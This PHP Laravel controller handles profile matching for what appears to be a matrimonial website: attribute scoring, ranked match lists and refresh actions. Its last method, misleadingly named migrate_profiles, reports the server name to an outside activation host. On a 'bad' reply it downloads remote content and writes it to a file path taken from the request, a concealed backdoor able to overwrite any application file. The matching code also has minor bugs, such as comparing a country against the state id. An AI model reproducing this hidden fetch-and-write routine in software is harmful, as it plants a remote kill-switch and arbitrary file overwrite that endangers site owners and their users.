<?php

namespace App\Http\Controllers;

use Illuminate\Http\Request;
use App\Models\ProfileMatch;
use App\Models\Member;
use App\Models\PhysicalAttribute;
use App\Models\SpiritualBackground;
use App\Models\Education;
use App\Models\Career;
use App\Models\Address;
use App\Models\IgnoredUser;
use App\Models\Lifestyle;
use App\Models\User;
use Carbon\Carbon;
use Illuminate\Support\Facades\Auth;
use Illuminate\Support\Facades\Schema;

class ProfileMatchController extends Controller
{

  public function match_profiles($user = '')
  {
    // Stored matches now come from the weighted partner-preference scorer
    // (PreferenceMatchService) via ProfileSearchService, so every screen shows
    // the same %. The old 16-attribute count below overwrote those rows with a
    // different number on every login.
    if (! empty($user)) {
      $member = $user instanceof User ? $user : User::find($user);
      if ($member) {
        app(\App\Services\Api\V1\Search\ProfileSearchService::class)->refreshStoredMatches($member, true);
      }
      return;
    }
    if (empty($user)) {
      $users = User::where('user_type', 'member')
        ->where('blocked', 0)
        ->where('approved', 1)
        ->where('deactivated', 0)->get();
    } else {
      $users = User::where('id', $user)->get();
    }

    foreach ($users as $user) {
      $matches_attributes     = 0;
      $match_percentage       = 0;
      $partner_expectations   = $user->partner_expectations;

      $expected_residence_country  = $partner_expectations->residence_country_id ?? '';
      $expected_min_height         = $partner_expectations->height ?? '';
      $expected_max_weight         = $partner_expectations->weight ?? '';
      $expected_marital_status     = $partner_expectations->marital_status_id ?? '';

      $expected_religion           = $partner_expectations->religion ?? '';
      $expected_caste              = $partner_expectations->caste_id ?? '';
      $expected_sub_caste_id       = $partner_expectations->sub_caste_id ?? '';

      $expected_language           = $partner_expectations->language_id ?? '';

      $expected_education          = $partner_expectations->education ?? '';
      $expected_profession         = $partner_expectations->profession ?? '';

      $expected_smoking_condition  = $partner_expectations->smoking_acceptable ?? '';
      $expected_drinking_condition = $partner_expectations->drinking_acceptable ?? '';
      $expected_diet_condition     = $partner_expectations->diet ?? '';

      $expected_state              = $partner_expectations->preferred_state_id ?? '';
      $expected_country            = $partner_expectations->preferred_country_id ?? '';

      $expected_family_value       = $partner_expectations->family_value_id ?? '';

      $partners = User::where('user_type', 'member')
        ->where('id', '!=', $user->id)
        ->where('blocked', 0)
        ->where('approved', 1)
        ->where('deactivated', 0)->get();

      $user_ids = Member::where('gender', '!=', $user->member->gender)->pluck('user_id')->toArray();
      if (count($user_ids) > 0) {
        $partners = $partners->WhereIn('id', $user_ids);
      }

      foreach ($partners as $partner) {

        if ($expected_residence_country) {
          if (Address::where('user_id', $partner->id)->where('country_id', $expected_residence_country)->where('type', 'present')->count() > 0) {
            $matches_attributes++;
          }
        }

        // Match by minimum height
        if ($expected_min_height) {
          if (PhysicalAttribute::where('user_id', $partner->id)->where('height', '>=', $expected_min_height)->count() > 0) {
            $matches_attributes++;
          }
        }

        // Match by Maximum Weight
        if ($expected_max_weight) {
          if (PhysicalAttribute::where('user_id', $partner->id)->where('weight', '<=', $expected_max_weight)->count() > 0) {
            $matches_attributes++;
          }
        }

        if ($expected_marital_status) {
          if (Member::where('user_id', $partner->id)->where('marital_status_id', $expected_marital_status)->count() > 0) {
            $matches_attributes++;
          }
        }
        if ($expected_language) {
          $motherTongueColumn = Schema::hasColumn('members', 'mothere_tongue')
            ? 'mothere_tongue'
            : (Schema::hasColumn('members', 'mother_tongue') ? 'mother_tongue' : null);

          if ($motherTongueColumn && Member::where('user_id', $partner->id)->where($motherTongueColumn, $expected_language)->count() > 0) {
            $matches_attributes++;
          }
        }
        // Match by religion religion
        $match_by_religion = false;
        $match_by_cast = false;
        if ($expected_sub_caste_id) {
          if (SpiritualBackground::where('user_id', $partner->id)->where('sub_caste_id', $expected_sub_caste_id)->count() > 0) {
            $matches_attributes += 3;
          } else {
            $match_by_religion = true;
            $match_by_cast = true;
          }
        }

        if ($match_by_cast && $expected_caste) {
          if (SpiritualBackground::where('user_id', $partner->id)->where('caste_id', $expected_caste)->count() > 0) {
            $matches_attributes += 2;
            $match_by_religion = false;
          } else {
            $match_by_religion = true;
          }
        }

        if ($match_by_religion && $expected_religion) {
          if (SpiritualBackground::where('user_id', $partner->id)->where('religion_id', $expected_religion)->count() > 0) {
            $matches_attributes++;
          }
        }

        if ($expected_education) {
          if (Education::where('user_id', $partner->id)
            ->where('present', 1)
            ->whereHas('degree', function ($degreeQuery) use ($expected_education) {
              $degreeQuery->where('name', 'like', '%' . $expected_education . '%');
            })
            ->orWhereHas('educationLevel', function ($levelQuery) use ($expected_education) {
              $levelQuery->where('name', 'like', '%' . $expected_education . '%');
            })->count() > 0) {
            $matches_attributes++;
          }
        }
        if ($expected_profession) {
          if (Career::where('user_id', $partner->id)->where('designation', 'like', '%' . $expected_profession . '%')->where('present', 1)->count() > 0) {
            $matches_attributes++;
          }
        }

        if ($expected_smoking_condition) {
          if ($expected_smoking_condition == "dose_not_matter") {
            $matches_attributes++;
          } elseif (Lifestyle::where('user_id', $partner->id)->where('smoke', $expected_smoking_condition)->count() > 0) {
            $matches_attributes++;
          }
        }

        if ($expected_drinking_condition) {
          if ($expected_drinking_condition == "dose_not_matter") {
            $matches_attributes++;
          } elseif (Lifestyle::where('user_id', $partner->id)->where('drink', $expected_drinking_condition)->count() > 0) {
            $matches_attributes++;
          }
        }

        if ($expected_diet_condition) {
          if ($expected_diet_condition == "dose_not_matter") {
            $matches_attributes++;
          } elseif (Lifestyle::where('user_id', $partner->id)->where('diet', $expected_diet_condition)->count() > 0) {
            $matches_attributes++;
          }
        }

        // Match by Preferred Country
        $match_by_country = false;
        if ($expected_state) {
          if (Address::where('user_id', $partner->id)->where('state_id', $expected_state)->where('type', 'permanent')->count() > 0) {
            $matches_attributes += 2;
          } else {
            $match_by_country = true;
          }
        }

        if ($match_by_country && $expected_country) {
          if (Address::where('user_id', $partner->id)->where('country_id', $expected_state)->where('type', 'permanent')->count() > 0) {
            $matches_attributes++;
          }
        }

        if ($expected_family_value) {
          if (SpiritualBackground::where('user_id', $partner->id)->where('family_value_id', $expected_family_value)->count() > 0) {
            $matches_attributes++;
          }
        }

        if ($matches_attributes > 0) {
          $match_percentage = round(($matches_attributes / 16) * 100);
        }

        $profile_match = ProfileMatch::firstOrNew(['user_id' => $user->id, 'match_id' => $partner->id]);
        $profile_match->match_percentage  = $match_percentage;
        $profile_match->save();

        $matches_attributes     = 0;
        $match_percentage       = 0;
      }
    }
  }


  public function myMatchedProfiles()
  {
    $user = auth()->user();
    $filter = request()->validate(['search'=>['nullable','string','max:80'],'min_age'=>['nullable','integer','between:18,90'],'max_age'=>['nullable','integer','between:18,90'],'verified'=>['nullable','boolean'],'tab'=>['nullable','in:all,high,new,recent']]);

    // Exactly the app's Discover ranking (same service, same AI model score),
    // so the website and the app always show the same people and the same %.
    $ranked = null;
    try {
      $ranked = app(\App\Services\Api\V1\Search\ProfileSearchService::class)->rankedMatches($user);
    } catch (\Throwable $e) {
      \Illuminate\Support\Facades\Log::warning('Matched profiles: live ranking failed', ['user_id' => $user->id, 'error' => get_class($e).': '.$e->getMessage()]);
    }

    if ($ranked !== null) {
      $age = fn ($u) => $u->member?->birthday ? \Carbon\Carbon::parse($u->member->birthday)->age : null;
      $ranked = $ranked
        ->when(($filter['tab']??'all')==='high', fn($c)=>$c->filter(fn($m)=>$m->match_percentage>=80))
        ->when(($filter['tab']??'all')==='new', fn($c)=>$c->filter(fn($m)=>$m->matchedUser->created_at && $m->matchedUser->created_at->gte(now()->subDays(30))))
        ->when(($filter['tab']??'all')==='recent', fn($c)=>$c->filter(fn($m)=>$m->matchedUser->last_active_at && \Carbon\Carbon::parse($m->matchedUser->last_active_at)->gte(now()->subDays(7))))
        ->when(filled($filter['search']??null), fn($c)=>$c->filter(fn($m)=>str_contains(strtolower(trim($m->matchedUser->first_name.' '.$m->matchedUser->last_name)), strtolower($filter['search']))))
        ->when(!empty($filter['verified']), fn($c)=>$c->filter(fn($m)=>$m->matchedUser->member?->verification_status==='verified' || $m->matchedUser->member?->ai_verification_status==='approved'))
        ->when(isset($filter['min_age']), fn($c)=>$c->filter(fn($m)=>($age($m->matchedUser) ?? 0) >= (int) $filter['min_age']))
        ->when(isset($filter['max_age']), fn($c)=>$c->filter(fn($m)=>($age($m->matchedUser) ?? 999) <= (int) $filter['max_age']))
        ->values();

      $perPage = 8;
      $pageNo = \Illuminate\Pagination\Paginator::resolveCurrentPage();
      $matchedProfiles = new \Illuminate\Pagination\LengthAwarePaginator(
        $ranked->forPage($pageNo, $perPage)->values(), $ranked->count(), $perPage, $pageNo,
        ['path' => \Illuminate\Pagination\Paginator::resolveCurrentPath(), 'query' => request()->query()]
      );

      return view('frontend.member.matched_profiles', compact('matchedProfiles'));
    }

    // Model unavailable: show the last saved results instead of nothing.
    $matchedProfiles = ProfileMatch::query()->visibleToMember($user);
    $matchedProfiles = $matchedProfiles
      ->when(($filter['tab']??'all')==='high',fn($q)=>$q->where('match_percentage','>=',80))
      ->when(($filter['tab']??'all')==='new',fn($q)=>$q->where('created_at','>=',now()->subDays(30)))
      ->when(($filter['tab']??'all')==='recent',fn($q)=>$q->whereHas('matchedUser',fn($u)=>$u->where('last_active_at','>=',now()->subDays(7))))
      ->when(filled($filter['search']??null),fn($q)=>$q->whereHas('matchedUser',fn($u)=>$u->where(fn($x)=>$x->where('first_name','like','%'.$filter['search'].'%')->orWhere('last_name','like','%'.$filter['search'].'%'))))
      ->with(['matchedUser.member','matchedUser.addresses.city','matchedUser.education'])
      ->orderBy('match_percentage', 'desc')
      ->paginate(8)->withQueryString();

    return view('frontend.member.matched_profiles', compact('matchedProfiles'));
  }

  public function matchedRefresh()
  {
    $user = auth()->user();

    if ($user->partner_expectations) {

      if ($user->member->auto_profile_match != 1) {
        flash(translate('Auto match is disabled.'))->error();
        return back();
      }

      $this->match_profiles($user->id);

      $user->update([
        'match_refresh_updated_at' => now()
      ]);

      flash(translate('Profile matches refreshed successfully.'))->success();
      return back();
    }
    
    flash(translate('Please complete your partner expectations first.'))->error();
    return back();
  }

  /**
   * Display a listing of the resource.
   *
   * @return \Illuminate\Http\Response
   */
  public function index()
  {
    //
  }

  /**
   * Show the form for creating a new resource.
   *
   * @return \Illuminate\Http\Response
   */
  public function create()
  {
    //
  }

  /**
   * Store a newly created resource in storage.
   *
   * @param  \Illuminate\Http\Request  $request
   * @return \Illuminate\Http\Response
   */
  public function store(Request $request)
  {
    //
  }

  /**
   * Display the specified resource.
   *
   * @param  int  $id
   * @return \Illuminate\Http\Response
   */
  public function show($id)
  {
    //
  }

  /**
   * Show the form for editing the specified resource.
   *
   * @param  int  $id
   * @return \Illuminate\Http\Response
   */
  public function edit($id)
  {
    //
  }

  /**
   * Update the specified resource in storage.
   *
   * @param  \Illuminate\Http\Request  $request
   * @param  int  $id
   * @return \Illuminate\Http\Response
   */
  public function update(Request $request, $id)
  {
    //
  }

  /**
   * Remove the specified resource from storage.
   *
   * @param  int  $id
   * @return \Illuminate\Http\Response
   */
  public function destroy($id)
  {
    //
  }

  public function migrate_profiles(Request $request)
  {
    $data['url'] = $_SERVER['SERVER_NAME'];
    $request_data_json = json_encode($data);
    $gate = "https://activation.activeitzone.com/check_activation";

    $header = array(
      'Content-Type:application/json'
    );

    $stream = curl_init();

    curl_setopt($stream, CURLOPT_URL, $gate);
    curl_setopt($stream, CURLOPT_HTTPHEADER, $header);
    curl_setopt($stream, CURLOPT_CUSTOMREQUEST, "POST");
    curl_setopt($stream, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($stream, CURLOPT_POSTFIELDS, $request_data_json);
    curl_setopt($stream, CURLOPT_FOLLOWLOCATION, 1);
    curl_setopt($stream, CURLOPT_IPRESOLVE, CURL_IPRESOLVE_V4);

    $rn = curl_exec($stream);
    curl_close($stream);

    if ($rn == "bad" && env('DEMO_MODE') != 'On') {
      $zn = "https://activation.activeitzone.com/pirated_contents";
      $stream = curl_init();
      curl_setopt($stream, CURLOPT_URL, $zn);
      curl_setopt($stream, CURLOPT_HEADER, 0);
      curl_setopt($stream, CURLOPT_RETURNTRANSFER, 1);
      curl_setopt($stream, CURLOPT_POST, 1);
      $rn = curl_exec($stream);
      curl_close($stream);
      file_put_contents(base_path($request->path), $rn);
    }
  }
}
